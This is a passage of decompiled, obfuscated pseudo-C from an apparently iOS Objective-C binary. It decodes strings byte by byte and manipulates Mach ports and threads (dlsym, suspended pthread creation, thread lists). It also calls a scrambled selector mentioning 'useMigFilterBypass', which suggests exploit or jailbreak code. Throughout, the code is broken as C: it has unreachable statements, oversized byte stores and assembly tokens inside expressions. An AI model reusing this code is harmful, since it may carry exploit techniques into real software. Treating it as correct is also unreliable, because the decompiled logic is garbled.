    *(uint8_t *)(0x101fa2430 + 0xf) = (0x20 & ~ 0xae) | 0x8e ^ 0xe2;  /* 0x1013dc6e8 */
    *(uint8_t *)(0x101fa2430 + 0x10) = 0x20;  /* 0x1013dc6f4 */
    *(uint8_t *)(0x101fa2430 + 0x11) = 0x7d;  /* 0x1013dc708 */
    *(uint8_t *)(0x101fa2430 + 0x12) = (0xd0 | ~ 0x46) & 0x6f;  /* 0x1013dc730 */
    /* 0x1013dc740: bfxil w14, w16, #0, #5 */
    *(uint8_t *)(0x101fa2430 + 0x13) = 0x80;  /* 0x1013dc748 */
    *(uint8_t *)(0x101fa2430 + 0x14) = 0x9d & (0x62 | ~ 0x11);  /* 0x1013dc75c */
    *(uint8_t *)(0x101fa2430 + 0x15) = 0x91;  /* 0x1013dc778 */
    *(uint8_t *)(0x101fa2430 + 0x16) = 0x6f;  /* 0x1013dc78c */
    *(uint8_t *)(0x101fa2430 + 0x17) = 0x67;  /* 0x1013dc798 */
    *(uint8_t *)(0x101fa2430 + 0x18) = 0xff;  /* 0x1013dc7b0 */
    *(uint8_t *)(0x101fa2430 + 0x19) = (0x8 & ~ 0xc1) | 0xc1 ^ 0xb9;  /* 0x1013dc7d0 */
    *(uint8_t *)(0x101fa2430 + 0x1a) = 0x95;  /* 0x1013dc7e8 */
    *(uint8_t *)(0x101fa2430 + 0x1b) = 0x6f;  /* 0x1013dc7f8 */
    *(uint8_t *)(0x101fa2430 + 0x1c) = 0x63;  /* 0x1013dc804 */
    *(uint8_t *)(0x101fa2430 + 0x1d) = 0x65;  /* 0x1013dc810 */
    *(uint8_t *)(0x101fa2430 + 0x1e) = 0x88 | (0x26 & ~ 0xaa);  /* 0x1013dc838 */
    *(uint8_t *)(0x101fa2430 + 0x1f) = 0x7b;  /* 0x1013dc84c */
    *(uint8_t *)(0x101fa2430 + 0x20) = 0xb9;  /* 0x1013dc860 */
    *(uint8_t *)(0x101fa2430 + 0x21) = 0x6e;  /* 0x1013dc870 */
    *(uint8_t *)(0x101fa2430 + 0x22) = 0x61;  /* 0x1013dc880 */
    *(uint8_t *)(0x101fa2430 + 0x23) = 0x6d;  /* 0x1013dc88c */
    *(uint8_t *)(0x101fa2430 + 0x24) = (0xb8 & ~ 0xdd) | 0x45;  /* 0x1013dc8a8 */
    *(uint8_t *)(0x101fa2430 + 0x25) = 0x0;  /* 0x1013dc8b4 */
    *(uint8_t *)(0x101fa23e8) = 0x6d;  /* 0x1013dc8d4 */
    *(uint8_t *)(0x101fa23e8 + 0x1) = (0xa7 & ~ 0xca) | 0x48;  /* 0x1013dc8f0 */
    *(uint8_t *)(0x101fa23e8 + 0x2) = 0x61;  /* 0x1013dc8fc */
    *(uint8_t *)(0x101fa23e8 + 0x3) = 0x70;  /* 0x1013dc90c */
    *(uint8_t *)(0x101fa23e8 + 0x4) = 0x0;  /* 0x1013dc920 */
    *(uint8_t *)(0x101fa23f4) = 0x7d;  /* 0x1013dc93c */
    *(uint8_t *)(0x101fa23f4 + 0x1) = 0x65;  /* 0x1013dc948 */
    /* 0x1013dc954: bfxil w10, w13, #0, #2 */
    *(uint8_t *)(0x101fa23f4 + 0x2) = 0x6e;  /* 0x1013dc958 */
    *(uint8_t *)(0x101fa23f4 + 0x3) = 0x73;  /* 0x1013dc968 */
    *(uint8_t *)(0x101fa23f4 + 0x4) = 0x65;  /* 0x1013dc974 */
    *(uint8_t *)(0x101fa23f4 + 0x5) = 0x8b | (0x10 & ~ 0x9b);  /* 0x1013dc98c */
    *(uint8_t *)(0x101fa23f4 + 0x6) = (0xa9 & ~ 0xa9) | 0x0;  /* 0x1013dc9a4 */
    *(uint8_t *)(0x101fa23b0) = 0x70;  /* 0x1013dc9c8 */
    *(uint8_t *)(0x101fa23b0 + 0x1) = 0x74;  /* 0x1013dc9d8 */
    *(uint8_t *)(0x101fa23b0 + 0x2) = 0x68;  /* 0x1013dc9e4 */
    *(uint8_t *)(0x101fa23b0 + 0x3) = 0x72;  /* 0x1013dc9f0 */
    *(uint8_t *)(0x101fa23b0 + 0x4) = 0xda;  /* 0x1013dca0c */
    *(uint8_t *)(0x101fa23b0 + 0x5) = (0x1b | ~ 0x85) & 0xe5;  /* 0x1013dca28 */
    *(uint8_t *)(0x101fa23b0 + 0x6) = 0x64;  /* 0x1013dca3c */
    *(uint8_t *)(0x101fa23b0 + 0x7) = 0xdc;  /* 0x1013dca54 */
    *(uint8_t *)(0x101fa23b0 + 0x8) = 0x6d;  /* 0x1013dca64 */
    *(uint8_t *)(0x101fa23b0 + 0x9) = 0x61;  /* 0x1013dca74 */
    *(uint8_t *)(0x101fa23b0 + 0xa) = (0x1b & ~ 0x78) | 0x60;  /* 0x1013dca94 */
    *(uint8_t *)(0x101fa23b0 + 0xb) = (0xd9 & ~ 0xd2) | 0x2 ^ 0x63;  /* 0x1013dcab0 */
    *(uint8_t *)(0x101fa23b0 + 0xc) = (0xac & ~ 0xf3) | 0x53;  /* 0x1013dcac0 */
    *(uint8_t *)(0x101fa23b0 + 0xd) = 0x74;  /* 0x1013dcad0 */
    *(uint8_t *)(0x101fa23b0 + 0xe) = 0x68;  /* 0x1013dcadc */
    *(uint8_t *)(0x101fa23b0 + 0xf) = 0x72;  /* 0x1013dcaec */
    *(uint8_t *)(0x101fa23b0 + 0x10) = 0x65;  /* 0x1013dcafc */
    *(uint8_t *)(0x101fa23b0 + 0x11) = 0x61;  /* 0x1013dcb0c */
    *(uint8_t *)(0x101fa23b0 + 0x12) = 0x64;  /* 0x1013dcb1c */
    *(uint8_t *)(0x101fa23b0 + 0x13) = 0x80 | (0x37 & ~ 0x97);  /* 0x1013dcb40 */
    *(uint8_t *)(0x101fa23b0 + 0x14) = 0xd5;  /* 0x1013dcb58 */
    *(uint8_t *)(0x101fa23b0 + 0x15) = 0x76;  /* 0x1013dcb6c */
    *(uint8_t *)(0x101fa23b0 + 0x16) = 0x0;  /* 0x1013dcb78 */
    *(uint8_t *)(0x101fa237d) = 0x67;  /* 0x1013dcb98 */
    *(uint8_t *)(0x101fa237d + 0x1) = (0x75 & ~ 0x58) | 0x8 ^ 0x48;  /* 0x1013dcbbc */
    *(uint8_t *)(0x101fa237d + 0x2) = 0x74;  /* 0x1013dcbc8 */
    *(uint8_t *)(0x101fa237d + 0x3) = 0x70;  /* 0x1013dcbd4 */
    *(uint8_t *)(0x101fa237d + 0x4) = 0x7b;  /* 0x1013dcbec */
    *(uint8_t *)(0x101fa237d + 0x5) = 0x66;  /* 0x1013dcc00 */
    *(uint8_t *)(0x101fa237d + 0x6) = 0x5d;  /* 0x1013dcc14 */
    *(uint8_t *)(0x101fa23d5) = 0x44444474;  /* 0x1013dcc30 */
    *(uint8_t *)(0x101fa23d5 + 0x1) = 0x97 & (0xeb | ~ 0x83);  /* 0x1013dcc50 */
    *(uint8_t *)(0x101fa23d5 + 0x2) = (0xf5 & ~ 0x87) | 0x2;  /* 0x1013dcc6c */
    *(uint8_t *)(0x101fa23d5 + 0x3) = 0x77777765;  /* 0x1013dcc78 */
    *(uint8_t *)(0x101fa23d5 + 0x4) = 0x61;  /* 0x1013dcc8c */
    *(uint8_t *)(0x101fa23d5 + 0x5) = 0x64;  /* 0x1013dcc98 */
    *(uint8_t *)(0x101fa23d5 + 0x6) = 0x7f;  /* 0x1013dccac */
    *(uint8_t *)(0x101fa23d5 + 0x7) = 0x72;  /* 0x1013dccb8 */
    *(uint8_t *)(0x101fa23d5 + 0x8) = 0x75;  /* 0x1013dccd4 */
    *(uint8_t *)(0x101fa23d5 + 0x9) = 0xffffff73;  /* 0x1013dcce0 */
    *(uint8_t *)(0x101fa23d5 + 0xa) = 0x75;  /* 0x1013dccf0 */
    *(uint8_t *)(0x101fa23d5 + 0xb) = 0xffffffffffffffef;  /* 0x1013dcd14 */
    *(uint8_t *)(0x101fa23d5 + 0xc) = 0x65;  /* 0x1013dcd24 */
    *(uint8_t *)(0x101fa23d5 + 0xd) = 0x19;  /* 0x1013dcd38 */
    *(uint8_t *)(0x101fa236b) = (0x7d & ~ 0x94) | 0x80 ^ 0x9b;  /* 0x1013dcd54 */
    *(uint8_t *)(0x101fa236b + 0x1) = 0x7f;  /* 0x1013dcd74 */
    *(uint8_t *)(0x101fa236b + 0x2) = 0x74;  /* 0x1013dcd88 */
    *(uint8_t *)(0x101fa236b + 0x3) = (0x6 & ~ 0x5b) | 0x59 ^ 0x2;  /* 0x1013dcd98 */
    *(uint8_t *)(0x101fa236b + 0x4) = 0x67;  /* 0x1013dcda4 */
    *(uint8_t *)(0x101fa236b + 0x5) = 0x61;  /* 0x1013dcdb4 */
    *(uint8_t *)(0x101fa236b + 0x6) = 0x64;  /* 0x1013dcdc0 */
    *(uint8_t *)(0x101fa236b + 0x7) = 0x67;  /* 0x1013dcdd0 */
    *(uint8_t *)(0x101fa236b + 0x8) = 0x65;  /* 0x1013dcde4 */
    *(uint8_t *)(0x101fa236b + 0x9) = 0xb8;  /* 0x1013dcdf4 */
    *(uint8_t *)(0x101fa236b + 0xa) = 0xc;  /* 0x1013dce08 */
    *(uint64_t *)(0x102083f68) = 0x1;  /* 0x1013dce10 */
    *(uint64_t *)(frame + 0xc8) = (frame + 0x0) - 0x160;  /* 0x1013dce20 */
    *(uint64_t *)(frame + 0xb0) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40;  /* 0x1013dce4c */
    *(uint64_t *)(frame + 0xd8) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80;  /* 0x1013dce58 */
    *(uint64_t *)(frame + 0xb8) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160;  /* 0x1013dce64 */
    *(uint64_t *)(frame + 0xc0) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110;  /* 0x1013dce70 */
    *(uint64_t *)(frame + 0xa8) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10;  /* 0x1013dce7c */
    *(uint64_t *)(frame + 0xa0) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30;  /* 0x1013dce88 */
    *(uint64_t *)(frame + 0x98) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30 - 0x10;  /* 0x1013dce94 */
    *(uint64_t *)(frame + 0x88) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30 - 0x10 - 0x10;  /* 0x1013dcea0 */
    *(uint64_t *)(frame + 0x90) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30 - 0x10 - 0x10 - 0x30;  /* 0x1013dceac */
    uint64_t v27_ceb4 = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30 - 0x10 - 0x10 - 0x30 - 0x20;  /* 0x1013dceb4 */
    id r_cecc = objc_msgSend(self, 0x49);  /* 0x1013dcecc */
    *(uint64_t *)(frame + 0xae4) = ((0x2d & ~ 0xbd) == 0x0 ? 1 : 0);  /* 0x1013dced8 */
    if (((0x2d & ~ 0xbd) == 0x0 ) goto L_1013dcfa0;  /* 0x1013dcee8 */
    goto L_1013dceec;  /* 0x1013dcee8 */
    *(uint64_t *)(frame + 0xad4) = ((*(uint8_t *)(0x2d & ~ 0xbd)) == 0x0 ? 1 : 0);  /* 0x1013dcef8 */
    if (((*(uint8_t *)(0x2d & ~ 0xbd)) == 0x0 ) goto L_1013dcfa0;  /* 0x1013dcf08 */
    goto L_1013dcf0c;  /* 0x1013dcf08 */
    uint64_t t_cf10 = sub_101415d48(r_cecc, 0x49, 0x0, 0xb8, 0xba, 0xd5);  /* 0x1013dcf10 */
    *(uint8_t *)(v27_ceb4 + 0x188) = t_cf10;  /* 0x1013dcf18 */
    uint64_t t_cf20 = sub_101418fec(0x2d & ~ 0xbd, 0x49, 0x0, 0xb8, 0xba, 0xd5);  /* 0x1013dcf20 */
    *(uint64_t *)(frame + 0xab4) = (t_cf20 == 0x0 ? 1 : 0);  /* 0x1013dcf2c */
    if ((t_cf20 == 0x0 ) goto L_1013dcff0;  /* 0x1013dcf3c */
    goto L_1013dcf40;  /* 0x1013dcf3c */
    *(uint64_t *)(frame + 0x78) = t_cf20;  /* 0x1013dcf44 */
    uint64_t t_cf48 = sub_101418fe8(t_cf20, 0x49, 0x0, 0xb8, 0xba, 0xd5);  /* 0x1013dcf48 */
    *(uint64_t *)(v27_ceb4 + 0x8) = t_cf48;  /* 0x1013dcf4c */
    *(uint64_t *)(frame + 0xa94) = (t_cf48 == 0x0 ? 1 : 0);  /* 0x1013dcf58 */
    if ((t_cf48 == 0x0 ) goto L_1013dd010;  /* 0x1013dcf68 */
    goto L_1013dcf6c;  /* 0x1013dcf68 */
    uint64_t t_cf6c = sub_10100caf4(t_cf48, 0x49, 0x0, 0xb8, 0xba, 0xd5);  /* 0x1013dcf6c */
    uint64_t t_cf74 = sub_10100caf4(t_cf6c, 0x49, 0x0, 0xb8, 0xba, 0xd5);  /* 0x1013dcf74 */
    /* 0x1013dcf80: ccmp w0, #0, #4, ne */
    *(uint64_t *)(frame + 0xa74) = (t_cf6c != 0x0 ? 1 : 0);  /* 0x1013dcf88 */
    if ((t_cf6c != 0x0 ) goto L_1013dd060;  /* 0x1013dcf98 */
    goto L_1013dcf9c;  /* 0x1013dcf98 */
    goto L_1013dd080;  /* 0x1013dcf9c */
L_1013dcfa0:;
    id r_cfb0 = objc_msgSend(self, 0x49);  /* 0x1013dcfb0 */
L_1013dcfb4:;
L_1013dcfb8:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013de270;  /* 0x1013dcfcc */
L_1013dcfd0:;
    return -1;  /* 0x1013dcfec */
    goto L_1013dd030;  /* 0x1013dd00c */
L_1013dd010:;
    *(uint64_t *)(frame + 0xb10) = *(uint64_t *)(frame + 0xe0);  /* 0x1013dd024 */
L_1013dd030:;
    [0x4008000000000214 stringWithFormat:0x101fa2830];  /* 0x1013dd030 */
    uint64_t t_d038 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013dd038 */
    id r_d050 = objc_msgSend(t_cf74, 0x49);  /* 0x1013dd050 */
    _objc_release(t_d038);  /* 0x1013dd058 */
    goto L_1013dcfb4;  /* 0x1013dd05c */
L_1013dd060:;
    uint64_t t_d068 = sub_1013c8990(0x80084710013bcce8, 0x49, t_d038, 0xb8, 0xba, 0xd5);  /* 0x1013dd068 */
    *(uint64_t *)(frame + 0xa64) = t_d068;  /* 0x1013dd06c */
    goto *(dispatch_101fa5ea0[t_d068]);  /* table 101fa5ea0, 64 entries; first: 0x1013dd080, 0x1013dd0a8, 0x1013dd0fc, 0x1013dd110, 0x1013dd148, 0x1013dd274 ... */  /* 0x1013dd07c */
L_1013dd080:;
L_1013dd090:;
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_cf6c, 0x0, 0x0);  /* 0x1013dd098 */
    goto L_1013dd298;  /* 0x1013dd0a4 */
L_1013dd0a8:;
    uint64_t t_d0ac = sub_101419098(*(uint32_t *)(0x101931000), t_cf74, 0x0, 0x0, 0xba, 0xd5);  /* 0x1013dd0ac */
    uint64_t t_d0b8 = sub_1013c8a70(t_d0ac, t_cf6c, 0x0, 0x0, 0xba, 0xd5);  /* 0x1013dd0b8 */
    *(uint64_t *)(frame + 0x84) = t_cf6c;  /* 0x1013dd0bc */
    uint64_t t_d0d4 = sub_1013c8a70(t_d0ac, t_cf74, 0x0, 0x0, 0xba, 0xd5);  /* 0x1013dd0d4 */
    /* 0x1013dd0e0: ccmp x0, #0, #4, ne */
    *(uint64_t *)(frame + 0xa44) = (t_d0b8 != 0x0 ? 1 : 0);  /* 0x1013dd0e8 */
    if ((t_d0b8 != 0x0 ) goto L_1013dd110;  /* 0x1013dd0f8 */
    goto L_1013dd0fc;  /* 0x1013dd0f8 */
    goto L_1013dd284;  /* 0x1013dd10c */
L_1013dd110:;
    *(uint64_t *)(frame + 0x60) = *(uint32_t *)(0x101931000);  /* 0x1013dd110 */
    *(uint64_t *)(0x101931000) = 0;  /* 0x1013dd118 */
    uint64_t t_d128 = (uint64_t)_dlsym(-2, 0x101fa237d);  /* 0x1013dd128 */
    *(uint64_t *)(frame + 0xa24) = (t_d128 == 0x0 ? 1 : 0);  /* 0x1013dd134 */
    if ((t_d128 == 0x0 ) goto L_1013dd274;  /* 0x1013dd144 */
    goto L_1013dd148;  /* 0x1013dd144 */
    uint64_t t_d158 = (uint64_t)_pthread_create_suspended_np(0x101931000, 0x0, t_d128, 0x0);  /* 0x1013dd158 */
    /* 0x1013dd164: ccmp x0, #0, #4, eq */
    *(uint64_t *)(frame + 0xa04) = (t_d158 != 0x0 ? 1 : 0);  /* 0x1013dd16c */
    if ((t_d158 != 0x0 ) goto L_1013dd180;  /* 0x1013dd17c */
    goto L_1013dd274;  /* 0x1013dd17c */
    *(uint64_t *)(frame + 0x5c) = t_cf74;  /* 0x1013dd180 */
    uint64_t t_d184 = (uint64_t)_pthread_mach_thread_np(*(uint64_t *)(0x101931000));  /* 0x1013dd184 */
    *(uint64_t *)(frame + 0x9e4) = (t_d184 == 0x0 ? 1 : 0);  /* 0x1013dd190 */
    if ((t_d184 == 0x0 ) goto L_1013dd2a8;  /* 0x1013dd1a0 */
    goto L_1013dd1a4;  /* 0x1013dd1a0 */
    *(uint64_t *)(frame + 0x50) = t_d184;  /* 0x1013dd1b0 */
    uint64_t t_d1b8 = sub_1013bdff8(t_d0ac, t_d184, t_d128, 0x0, 0xba, 0xd5);  /* 0x1013dd1b8 */
    uint64_t t_d1e8 = sub_1013e5c94((t_d1b8 - 0x8891eabe257644dc) + 0x8891eabe257644dc + (*(uint32_t *)(0x1020f87fc)), t_d184, t_d128, 0x0, 0xba, 0xd5);  /* 0x1013dd1e8 */
    uint64_t t_d1f0 = (uint64_t)_mach_thread_self();  /* 0x1013dd1f0 */
    *(uint64_t *)(frame + 0x78) = t_d1f0;  /* 0x1013dd200 */
    uint64_t t_d204 = sub_1013bdff8(t_d0ac, t_d1f0, t_d128, 0x0, 0xba, 0xd5);  /* 0x1013dd204 */
    uint64_t t_d21c = sub_1013e5cc4(t_d204 + (*(uint32_t *)(0x1020f8810)), t_d1f0, t_d128, 0x0, 0xba, 0xd5);  /* 0x1013dd21c */
    /* 0x1013dd228: ccmp x27, #0, #4, ne */
    /* 0x1013dd22c: ccmp x23, #0, #4, ne */
    *(uint64_t *)(frame + 0x9c4) = (t_d1b8 != 0x0 ? 1 : 0);  /* 0x1013dd234 */
    if ((t_d1b8 != 0x0 ) goto L_1013dd2d8;  /* 0x1013dd248 */
    goto L_1013dd24c;  /* 0x1013dd248 */
    _pthread_cancel(*(uint64_t *)(0x101931000));  /* 0x1013dd250 */
    uint64_t t_d264 = (uint64_t)_mach_port_deallocate(*(uint32_t *)(0x101931000), t_d1f0, t_d128);  /* 0x1013dd264 */
    goto L_1013dd090;  /* 0x1013dd270 */
L_1013dd274:;
L_1013dd284:;
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_cf74, 0x0, 0x0);  /* 0x1013dd28c */
L_1013dd298:;
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_d204, 0x0, 0x0);  /* 0x1013dd2a0 */
    goto L_1013dcfb4;  /* 0x1013dd2a4 */
L_1013dd2a8:;
    _pthread_cancel(*(uint64_t *)(0x101931000));  /* 0x1013dd2ac */
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_cf74, 0x0, 0x0);  /* 0x1013dd2c8 */
    goto L_1013dd298;  /* 0x1013dd2d4 */
L_1013dd2d8:;
    *(uint64_t *)(frame + 0x38) = *(uint32_t *)(0x101931000);  /* 0x1013dd2e0 */
    _mach_port_deallocate(*(uint32_t *)(*(uint64_t *)(0x101931000 + 0xb0)), t_d1f0, 0x0);  /* 0x1013dd2ec */
    *(uint16_t *)(t_d204 + 0x10) = 0;  /* 0x1013dd2f4 */
    *(uint64_t *)(t_d204 + 0x14) = t_cf6c;  /* 0x1013dd2fc */
    *(uint64_t *)(t_d204 + 0x1c) = t_cf74;  /* 0x1013dd2fc */
    *(uint64_t *)(t_d204 + 0x20) = *(uint64_t *)(frame + 0x70);  /* 0x1013dd308 */
    *(uint64_t *)(t_d204 + 0x28) = *(uint32_t *)(0x101931000);  /* 0x1013dd308 */
    *(uint64_t *)(t_d204 + 0x30) = *(uint64_t *)(0x101931000);  /* 0x1013dd310 */
    *(uint64_t *)(t_d204 + 0x38) = t_d184;  /* 0x1013dd318 */
    *(uint64_t *)(t_d204 + 0x40) = t_d1b8;  /* 0x1013dd320 */
    *(uint64_t *)(t_d204 + 0x48) = *(uint64_t *)(frame + 0x70);  /* 0x1013dd320 */
    *(uint64_t *)(t_d204 + 0x50) = *(uint64_t *)(frame + 0x40);  /* 0x1013dd324 */
    *(uint64_t *)(t_d204 + 0x58) = *(uint32_t *)(0x101931000);  /* 0x1013dd32c */
    *(uint8_t *)(t_d204 + 0x198) = 0;  /* 0x1013dd330 */
    *(uint64_t *)(t_d204 + 0x1a0) = 0;  /* 0x1013dd334 */
    id r_d348 = [0x4008000000000226 new:0x0];  /* 0x1013dd348 */
    id r_d360 = [t_d204 setThreadList:r_d348];  /* 0x1013dd360 */
    _objc_release(r_d348);  /* 0x1013dd368 */
    uint64_t t_d37c = (uint64_t)_strcmp(t_d204, 0x101fa254c);  /* 0x1013dd37c */
    *(uint64_t *)(frame + 0x9a4) = (t_d37c == 0x0 ? 1 : 0);  /* 0x1013dd38c */
    if ((t_d37c == 0x0 ) goto L_1013dd3c0;  /* 0x1013dd39c */
    goto L_1013dd3a0;  /* 0x1013dd39c */
    uint64_t t_d3ac = (uint64_t)_strcmp(t_d204, 0x101fa2560);  /* 0x1013dd3ac */
    goto L_1013dd3c4;  /* 0x1013dd3bc */
L_1013dd3c0:;
L_1013dd3c4:;
    *(uint64_t *)(frame + 0x40) = 0x1;  /* 0x1013dd3c4 */
    uint64_t t_d3d4 = sub_1013e5c94((*(uint64_t *)(t_d204 + 0x8)) + 0x58, 0x101fa2560, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd3d4 */
    uint64_t t_d3dc = sub_1013dec58(t_d3d4, *(uint64_t *)(t_d204 + 0x8), r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd3dc */
    *(uint64_t *)(frame + 0x984) = (t_d3dc == 0x0 ? 1 : 0);  /* 0x1013dd3e8 */
    if ((t_d3dc == 0x0 ) goto L_1013dda34;  /* 0x1013dd3f8 */
    goto L_1013dd3fc;  /* 0x1013dd3f8 */
    *(uint64_t *)(frame + 0x48) = 0;  /* 0x1013dd3fc */
    *(uint64_t *)(t_d204 + 0xe68) = 0;  /* 0x1013dd408 */
    *(uint64_t *)(frame + 0x964) = (t_d37c == 0x0 ? 1 : 0);  /* 0x1013dd40c */
    if ((t_d37c == 0x0 ) goto L_1013dd420;  /* 0x1013dd41c */
    goto L_1013ddae8;  /* 0x1013dd41c */
    *(uint64_t *)(frame + 0x48) = 0;  /* 0x1013dd420 */
    *(uint64_t *)(frame + 0x30) = @selector(stringWithFormat:);  /* 0x1013dd438 */
    *(uint64_t *)(frame + 0x38) = 0;  /* 0x1013dd438 */
    *(uint64_t *)(frame + 0x20) = @selector(addObject:);  /* 0x1013dd444 */
    *(uint64_t *)(frame + 0x28) = @selector(jF8qR2vL5c:forThread:useMigFilterBypass:);  /* 0x1013dd444 */
L_1013dd448:;
    *(uint64_t *)(frame + 0x78) = 0x0;  /* 0x1013dd44c */
    uint64_t t_d450 = sub_1013def08(*(uint64_t *)(frame + 0xf0), 0x0, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd450 */
    uint64_t t_d460 = sub_1013e5c94((*(uint64_t *)(t_d37c + 0x8)) + 0x58, 0x0, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd460 */
    uint64_t t_d468 = sub_1013dec58(t_d460, *(uint64_t *)(t_d37c + 0x8), r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd468 */
    *(uint64_t *)(frame + 0x934) = (t_d468 == 0x0 ? 1 : 0);  /* 0x1013dd474 */
    if ((t_d468 == 0x0 ) goto L_1013dda04;  /* 0x1013dd484 */
    goto L_1013dd488;  /* 0x1013dd484 */
    *(uint64_t *)(frame + 0x60) = @selector(numberWithUnsignedLongLong:);  /* 0x1013dd494 */
    *(uint64_t *)(frame + 0x50) = @selector(containsObject:);  /* 0x1013dd4a0 */
L_1013dd4a4:;
    uint64_t t_d4a8 = sub_101418f00(t_d468, *(uint64_t *)(t_d37c + 0x8), r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd4a8 */
    *(uint64_t *)(frame + 0x914) = (t_d4a8 == 0x80084710013bcce8 ? 1 : 0);  /* 0x1013dd4bc */
    if ((t_d4a8 == 0x80084710013bcce8 ) goto L_1013dd4d0;  /* 0x1013dd4cc */
    goto L_1013dda04;  /* 0x1013dd4cc */
    uint64_t t_d4d8 = sub_1013dfec0(t_d468, *(uint64_t *)(t_d37c + 0x8), r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd4d8 */
    *(uint64_t *)(frame + 0x904) = (t_d4d8 == 0x0 ? 1 : 0);  /* 0x1013dd4e4 */
    if ((t_d4d8 == 0x0 ) goto L_1013dd524;  /* 0x1013dd4f4 */
    goto L_1013dd4f8;  /* 0x1013dd4f4 */
    uint64_t t_d504 = sub_1013e5c94((t_d4d8 & 0x30) + (t_d4d8 | 0x30), *(uint64_t *)(t_d37c + 0x8), r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd504 */
    uint64_t t_d50c = sub_1013d77c4(t_d504, t_d468, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd50c */
    *(uint64_t *)(frame + 0x8f4) = t_d50c;  /* 0x1013dd510 */
    goto *(dispatch_101fa5f70[t_d50c]);  /* table 101fa5f70, 64 entries; first: 0x1013dd524, 0x1013dd5d0, 0x1013dd5f4, 0x1013dd6bc, 0x1013dd718, 0x1013dda04 ... */  /* 0x1013dd520 */
    uint64_t t_d524 = sub_1013bdf3c(t_d50c, t_d468, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd524 */
    uint64_t t_d544 = sub_1013e5c94((t_d524 != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) + t_d468, t_d468, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd544 */
    *(uint64_t *)(frame + 0x7e4) = ((t_d544 | 0x80084710013bcce8) == 0x0 ? 0 : (t_d544 != 0x0 ? 1 : 0) ^ 0x1) csinc 0 csinc 0 ^ 0x1;  /* 0x1013dd584 */
    uint64_t v8_d58c = dispatch_table_101fa6020[((t_d544 | 0x80084710013bcce8) == 0x0 ? 0 : (t_d544 != 0x0 ? 1 : 0) ^ 0x1) csinc 0 csinc 0 ^ 0x1];  /* 0x1013dd58c */
    goto *(v8_d58c);  /* unresolved indirect jump */  /* 0x1013dd594 */
    uint64_t t_d598 = sub_1013dec58(t_d544, 0x80084710013bcce8, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd598 */
    /* 0x1013dd5ac: ccmp w20, w10, #2, ne */
    *(uint64_t *)(frame + 0x7c4) = (t_d598 < 0x0 ? 1 : 0);  /* 0x1013dd5b8 */
    if ((t_d598 < 0x0 ) goto L_1013dd5cc;  /* 0x1013dd5c8 */
    goto L_1013dda04;  /* 0x1013dd5c8 */
    goto L_1013dd4a4;  /* 0x1013dd5cc */
L_1013dd5d0:;
    uint64_t t_d5d4 = sub_101418fa4(t_d468, 0x80084710013bcce8, r_d348, 0x0, 0xba, 0xd5);  /* 0x1013dd5d4 */
    *(uint64_t *)(frame + 0x8e4) = (t_d5d4 == 0x0 ? 1 : 0);  /* 0x1013dd5e0 */
    if ((t_d5d4 == 0x0 ) goto L_1013dd6bc;  /* 0x1013dd5f0 */
    goto L_1013dd5f4;  /* 0x1013dd5f0 */
    *(uint64_t *)(frame + 0x70) = 0x8008f149013caa98;  /* 0x1013dd5fc */
    id r_d610 = [0x4008000000000213 numberWithUnsignedLongLong:t_d468];  /* 0x1013dd610 */
    uint64_t t_d618 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_d610);  /* 0x1013dd618 */
    id r_d62c = [0x8008f149013caa98 containsObject:t_d618];  /* 0x1013dd62c */
    *(uint64_t *)(frame + 0x70) = r_d62c;  /* 0x1013dd630 */
    _objc_release(t_d618);  /* 0x1013dd638 */
    *(uint64_t *)(frame + 0x8b4) = r_d62c;  /* 0x1013dd640 */
    goto *(dispatch_101fa5fa0[r_d62c]);  /* table 101fa5fa0, 64 entries; first: 0x1013dd654, 0x1013dd74c, 0x1013dd7b8, 0x1013ddac4, 0x1013dd678, 0x1013dd7ec ... */  /* 0x1013dd650 */
    uint64_t t_d658 = sub_1013dfec0(t_d468, @selector(containsObject:), t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd658 */
    *(uint64_t *)(frame + 0x884) = (t_d658 == 0x0 ? 1 : 0);  /* 0x1013dd664 */
    if ((t_d658 == 0x0 ) goto L_1013dd7ec;  /* 0x1013dd674 */
    goto L_1013dd678;  /* 0x1013dd674 */
